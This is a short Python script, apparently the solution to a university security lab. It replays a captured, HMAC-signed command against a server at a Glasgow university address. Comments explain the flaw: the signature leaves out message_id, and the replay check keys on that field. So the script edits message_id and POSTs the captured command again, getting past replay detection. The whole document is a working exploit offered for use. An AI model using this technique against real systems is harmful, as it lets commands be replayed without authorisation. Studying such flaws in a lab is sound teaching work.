import json
from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5022"
file_path = "./assets/captured-command.json"
# print(json.dumps(json.load(urlopen(BASE_URL + "/capture")), indent=2))

# Bug: server.py's HMAC tag covers sender_id, partial_iv and payload, but
# the duplicate/replay check tracks message_id instead of partial_iv.
# message_id isn't signed, so we can change it to any new value while
# keeping the signed fields (and tag) untouched, bypassing replay detection
# without breaking the signature.

# 0. change" message_id" in ./assets/captured-command.json to an unseen value

# 1. Read the JSON file from your local folder
with open(file_path, 'r', encoding='utf-8') as f:
    payload_data = json.load(f)

# 2. Convert the payload data into raw JSON bytes
json_bytes = json.dumps(payload_data).encode('utf-8')

# 3. Prepare the POST request to /command
post_url = BASE_URL + "/command"
req = Request(post_url, data=json_bytes)

# 4. Add the required content header
req.add_header('Content-Type', 'application/json')

# 5. Send the POST request and print the server's response
print(urlopen(req).read().decode())